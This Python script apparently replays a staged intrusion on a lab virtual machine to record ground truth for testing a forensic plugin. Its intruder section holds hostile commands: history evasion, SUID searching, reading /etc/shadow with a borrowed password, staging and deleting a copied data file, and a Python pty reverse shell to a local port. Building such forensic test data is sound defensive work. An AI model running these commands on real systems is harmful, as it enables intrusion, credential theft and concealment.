#!/usr/bin/env python3
"""Plays the sample incident against the lab machine and records the truth.

Everything typed here is invented. Each session is a real SSH or console login,
and every byte sent and received is written to the truth directory, so that the
plugin output can be compared with what really happened.
"""

import argparse
import json
import os
import pathlib
import random
import subprocess
import time

import callback
import pexpect

PASSWORDS = {"mira": "Harbour-Lamp-42", "svc-deploy": "Quiet-Otter-77"}
KEYBOARD = {
    " ": "spc", "-": "minus", ".": "dot", "/": "slash", "\n": "ret",
    "|": "shift-backslash", "_": "shift-minus", ",": "comma",
}  # fmt: skip


class Session:
    """One SSH login with a person's typing speed."""

    def __init__(self, lab: "Lab", name: str, user: str, size=(40, 120)) -> None:
        self.name = name
        self.commands = lab.commands
        self.random = random.Random(name)
        self.child = pexpect.spawn(
            "ssh",
            [*lab.options, "-p", str(lab.port), f"{user}@127.0.0.1"],
            dimensions=size,
            env={**os.environ, "TERM": "xterm-256color"},
        )
        self.child.logfile_send = open(lab.truth / f"{name}.sent", "wb")
        self.child.logfile_read = open(lab.truth / f"{name}.received", "wb")
        self.child.expect(r"[$#] ", timeout=60)

    def type(self, text: str, enter: str = "\r", settle: float = 0.8) -> None:
        self.note(text)
        for char in text + enter:
            self.child.send(char)
            time.sleep(self.random.uniform(0.01, 0.05))
        self.drain(settle)

    def note(self, text: str) -> None:
        """Records a command as it reads after correcting typing errors."""
        kept: list = []
        for char in text.split("\t")[0]:
            if char == "\x7f":
                kept.pop()
            else:
                kept.append(char)
        if kept and text not in (*PASSWORDS.values(), "exit"):
            self.commands.append([self.name, "".join(kept)])

    def paste(self, text: str) -> None:
        self.note(text)
        self.child.send(f"\x1b[200~{text}\x1b[201~")
        self.drain(0.4)
        self.type("", settle=4)

    def answer(self, command: str, password: str) -> None:
        """Types a command and then the password that it asks for."""
        self.type(command, settle=0)
        self.child.expect("(?i)password[^\r\n]*: ?", timeout=20)
        time.sleep(0.5)
        self.type(password, settle=1.5)

    def drain(self, seconds: float) -> None:
        end = time.time() + seconds
        while time.time() < end:
            try:
                self.child.read_nonblocking(65536, 0.1)
            except pexpect.TIMEOUT:
                continue
            except pexpect.EOF:
                return


class Lab:
    def __init__(self, arguments: argparse.Namespace) -> None:
        self.port = arguments.port
        self.machine = arguments.machine
        self.truth = arguments.truth
        self.truth.mkdir(parents=True, exist_ok=True)
        self.commands: list = []
        self.options = [
            "-q", "-i", str(arguments.key),
            "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
        ]  # fmt: skip

    def run(self, command: str, user: str = "svc-deploy") -> str:
        target = ["-p", str(self.port), f"{user}@127.0.0.1", command]
        return subprocess.run(
            ["ssh", "-n", *self.options, *target],
            check=True,
            capture_output=True,
            text=True,
        ).stdout

    def monitor(self, *lines: str) -> None:
        script = pathlib.Path(__file__).with_name("vm.sh")
        subprocess.run(["bash", str(script), "key", self.machine, *lines], check=True)

    def console(self, text: str) -> None:
        """Types on the keyboard of the machine itself."""
        keys = [
            KEYBOARD.get(char, f"shift-{char.lower()}" if char.isupper() else char)
            for char in text
        ]
        self.monitor(*(f"sendkey {key}" for key in keys))
        with open(self.truth / "console.sent", "ab") as record:
            record.write(text.encode())


def play(lab: Lab) -> list:
    """Runs all sessions and returns the ones that must stay open."""
    here = pathlib.Path(__file__).parent
    subprocess.run(
        ["scp", *lab.options, "-P", str(lab.port), str(here / "callback.py"),
         "svc-deploy@127.0.0.1:/tmp/callback.py"], check=True,
    )  # fmt: skip

    # Not every distribution ships tmux and dash; script and sh stand in for them
    multiplexer = lab.run("command -v tmux >/dev/null && echo tmux new -s ops || "
                          "echo script -q /dev/null").strip()  # fmt: skip
    other_shell = lab.run("command -v dash >/dev/null && echo dash || echo sh").strip()

    # 1. An administrator works in tmux and uses sudo inside it
    admin = Session(lab, "admin", "mira")
    admin.type(multiplexer, settle=2)
    admin.type("ls -l /srv/ledger")
    admin.answer("sudo systemctl status ssh --no-pager | head -4", PASSWORDS["mira"])
    admin.type("df -h /")

    # 2. The intruder, who avoids the shell history
    intruder = Session(lab, "intruder", "svc-deploy")
    intruder.type("unset HISTFILE; set +o history")
    intruder.type("id; hostname")
    intruder.type("cat /srv/legder\x7f\x7f\x7f\x7fdger/acc\t")
    intruder.paste("find / -perm -4000 -type f 2>/dev/null | head -5")
    intruder.type(other_shell, settle=2)
    intruder.type("echo lab-marker-other-shell; cat /etc/hostname")
    intruder.type("exit")
    intruder.type("python3 -q", settle=3)
    intruder.type("import os; os.listdir('/srv/ledger')")
    intruder.type("exit()")
    intruder.answer("ssh -o StrictHostKeyChecking=no mira@127.0.0.1", PASSWORDS["mira"])
    intruder.answer("sudo wc -l /etc/shadow", PASSWORDS["mira"])
    intruder.type("clear; uptime")
    intruder.type("tail -1 /srv/ledger/accounts.csv")

    # 3. A shell that connects back and gets a terminal from Python
    lab.run("nohup python3 /tmp/callback.py >/dev/null 2>&1 & sleep 1")
    lab.run(
        "nohup setsid python3 -c 'import os, pty, socket; "
        's = socket.create_connection(("127.0.0.1", 4444)); '
        '[os.dup2(s.fileno(), n) for n in range(3)]; pty.spawn("/bin/sh")\' '
        ">/dev/null 2>&1 & sleep 8"
    )

    # 4. Somebody logs in on the machine's own keyboard and screen
    lab.monitor("sendkey ret")
    time.sleep(1)
    lab.console("mira\n")
    time.sleep(2)
    lab.console(PASSWORDS["mira"] + "\n")
    time.sleep(8)
    lab.console("head -3 /srv/ledger/accounts.csv\n")
    time.sleep(1)
    lab.console("who -b\n")
    time.sleep(2)

    state = {
        "kernel": lab.run("uname -r").strip(),
        "who": lab.run("who"),
        "processes": lab.run("ps -eo pid,ppid,tty,user,lstart,args"),
        "terminals": lab.run("stat -c '%n %x|%y|%z' /dev/pts/[0-9]* /dev/tty1"),
    }
    (lab.truth / "state.json").write_text(json.dumps(state, indent=1))

    # 5. A session that is closed again before the image is taken
    early = Session(lab, "closed", "svc-deploy")
    early.type("w -h -s")
    early.type("cp /srv/ledger/accounts.csv /tmp/.a1.csv")
    early.type("gzip /tmp/.a1.csv")
    early.type("ls -la /tmp/.a1.csv.gz")
    early.type("echo lab-marker-closed-session")
    early.type("rm -f /tmp/.a1.csv.gz")
    early.type("exit", settle=2)

    lab.commands += [["callback", line] for line in callback.COMMANDS]
    lab.commands += [
        ["console", "head -3 /srv/ledger/accounts.csv"],
        ["console", "who -b"],
    ]
    (lab.truth / "commands.json").write_text(json.dumps(lab.commands, indent=1))
    for session in (admin, intruder):
        session.drain(10)
    return [admin, intruder]


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--machine", required=True)
    parser.add_argument("--port", type=int, default=22501)
    parser.add_argument("--key", type=pathlib.Path, required=True)
    parser.add_argument("--truth", type=pathlib.Path, required=True)
    parser.add_argument("--image", type=pathlib.Path, required=True)
    arguments = parser.parse_args()
    lab = Lab(arguments)
    still_open = play(lab)
    script = pathlib.Path(__file__).with_name("vm.sh")
    subprocess.run(
        ["bash", str(script), "dump", arguments.machine, str(arguments.image)],
        check=True,
    )
    # What the image holds must also be in the recording: tmux redraws its clock
    for session in still_open:
        session.drain(2)
        session.child.close()


if __name__ == "__main__":
    main()
